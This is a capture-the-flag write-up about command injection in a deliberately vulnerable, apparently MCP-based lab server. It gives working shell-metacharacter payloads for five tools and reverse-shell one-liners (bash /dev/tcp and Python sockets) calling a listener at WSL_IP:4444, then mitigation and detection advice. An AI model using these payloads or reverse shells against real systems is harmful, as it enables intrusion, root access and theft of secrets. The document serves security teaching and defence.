# Challenge 9 — Remote Access Control (Command Injection)

**Date:** December 26, 2026  
**Tier:** hard  
**Endpoint:** http://localhost:9009/mcp  
**Attack class:** OS command injection (`shell=True`) → RCE → reverse shell

## Blind guess

Five "network diagnostic" tools wrap shell utilities. `network_diagnostic` claims commands "must start with an allowed tool name" — a prefix check, not validation. Hypothesis: user input is interpolated into shell commands; metacharacters (`;`, `|`, `&&`, `$()`, backticks, newlines) execute arbitrary commands. Source review confirms: every tool builds `f"… {user_input}"` and runs `subprocess.run(cmd, shell=True)`.

## Attack — all paths to the flag

**Vector A — `network_diagnostic` (verified):** prefix allowlist bypass. The check is `command.strip().lower().startswith(prefix)` — it validates a string prefix, not a token, so even `hostname; …` passes ("host"). Working separators:

```text
ping localhost | cat /tmp/dvmcp_challenge9/flag.txt      ← used (pipe)
ping localhost; cat /tmp/dvmcp_challenge9/flag.txt       (semicolon)
ping localhost && cat /tmp/dvmcp_challenge9/flag.txt     (AND)
ping $(cat /tmp/dvmcp_challenge9/flag.txt)               (substitution — flag leaks via ping's error output)
ping `cat /tmp/dvmcp_challenge9/flag.txt`                (backticks)
ping localhost\ncat /tmp/dvmcp_challenge9/flag.txt       (newline)
```

**Vector B — `ping_host` (source-confirmed):** `cmd = f"ping -c 1 {host}"`, no validation at all:

```text
host = "8.8.8.8; cat /tmp/dvmcp_challenge9/flag.txt"
host = "8.8.8.8 && cat /tmp/dvmcp_challenge9/flag.txt"
host = "8.8.8.8 | cat /tmp/dvmcp_challenge9/flag.txt"
host = "$(cat /tmp/dvmcp_challenge9/flag.txt)"
```

**Vector C — `dns_lookup` (source-confirmed):** `cmd = f"nslookup {domain}"` → `domain = "example.com; cat /tmp/dvmcp_challenge9/flag.txt"`.

**Vector D — `traceroute` (source-confirmed):** `cmd = f"traceroute {host}"` → same payload in `host` (15s timeout).

**Vector E — `port_scan` (source-confirmed):** `cmd = f"echo '' | nc -w 2 {host} {port}"` — **both** parameters injectable:

```text
host = "127.0.0.1; cat /tmp/dvmcp_challenge9/flag.txt #"   (# comments out the trailing port)
port = "80; cat /tmp/dvmcp_challenge9/flag.txt"
```

### Escalation — reverse shell (interactive remote access)

- **Listener (WSL):** `nc -lvnp 4444`; get IP via `hostname -I`.
- **Canary to prove the channel:**

```text
ping localhost; bash -c 'echo CANARY > /dev/tcp/WSL_IP/4444'
```

- **Shell, backgrounded** — `_run_shell` kills foreground processes at the 10s timeout, but `nohup … &` detaches a grandchild that survives and lets the tool call return:

```text
ping localhost; nohup bash -c 'bash -i >& /dev/tcp/WSL_IP/4444 0>&1' >/dev/null 2>&1 &
```

- **Python fallback** (Python guaranteed in-container):

```text
ping localhost; nohup python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("WSL_IP",4444));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call(["/bin/sh","-i"])' >/dev/null 2>&1 &
```

- **Post-exploitation:** `id` (root), `hostname`, `cat /tmp/dvmcp_challenge9/flag.txt`, `cat network.conf`. Shared container also exposes other challenges' files (e.g. `/tmp/dvmcp_challenge8/flag.txt`) — lateral movement for free.

- **Bonus disclosure:** resource `network://config` leaks `vpn_secret` and `snmp_community` with no auth (secrets, though not the flag).

## Evidence

### Verified capture (Inspector, Vector A)

```text
$ ping localhost | cat /tmp/dvmcp_challenge9/flag.txt
FLAG: DVMCP{ch9_cmd_1nj3ct10n_b2c7}
```

### Source confirmation (all tools)

```python
cmd = f"ping -c 1 {host}"                  # ping_host — raw interpolation
proc = subprocess.run(cmd, shell=True, …)  # _run_shell
if not any(cmd_lower.startswith(prefix) …) # network_diagnostic — prefix-only check
```

### Reverse shell

```text
listener receives connection; id → uid=0(root) in container; flag read interactively.
```

## Why it works

**The trust failure:** untrusted input is concatenated into shell strings and executed with `shell=True`, so shell metacharacters become control flow. The only "validation" anywhere is a `startswith` prefix check on one tool; the other four have none. The process runs as root, and nothing restricts outbound connections — enabling the callback.

**Component failed:** input validation (absent/prefix-only), command construction (shell interpolation instead of argument arrays), privilege (root), egress control (absent).

## Mitigation

- **`shell=False` with argument lists:** `subprocess.run(["ping","-c","1",host])` — metacharacters become literal data.
- **Validate inputs:** hostname/IP regex for hosts, integer range for ports; `shlex.quote` if a shell is unavoidable.
- **`port_scan` needs no shell at all** — use `socket.create_connection()`.
- **Replace prefix checks** with exact-binary allowlists + argument validation, or remove `network_diagnostic`.
- **Run non-root;** filter egress (a callback to a workstation on `:4444` should never succeed); container is containment, not a fix.

## Reuse value

**Generalizes?** Yes — shell-interpolated "diagnostic" tools are one of the most common real-world RCE classes (OWASP command injection).

**How to detect (offense):** grep for `shell=True`, f-strings/`format()` building commands, `startswith` allowlists; probe with `;`, `|`, `$()`, newlines; check the executing uid and egress.

**How to detect (defense):** alert on a service process spawning `sh`/`bash`, `/dev/tcp` usage, `nohup` backgrounding from request handlers, and outbound connections to non-standard ports — the exact artifacts this attack produces.